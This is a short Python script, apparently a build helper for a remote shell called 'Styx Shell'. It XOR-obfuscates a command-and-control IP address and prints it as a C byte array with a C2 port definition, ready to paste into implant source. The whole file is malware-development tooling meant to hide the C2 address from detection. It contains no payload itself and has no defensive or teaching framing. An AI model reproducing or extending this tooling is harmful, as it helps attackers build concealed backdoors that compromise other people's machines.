#!/usr/bin/env python3
"""
IP + PORT ENCRYPTOR for Styx Shell
Usage: python3 encrypt_config.py 192.168.0.168 63350
"""
import sys

ip = sys.argv[1] if len(sys.argv) > 1 else "192.168.0.168"
port = sys.argv[2] if len(sys.argv) > 2 else "63350"

encrypted = []
for c in ip:
    encrypted.append("0x%02X" % (ord(c) ^ 0x7F))

print("static const unsigned char E_IP[] = {")
print("    " + ",".join(encrypted))
print("};")
print("#define C2_PORT %s" % port)
print("// DEC(ip, E_IP, %d);" % len(ip))
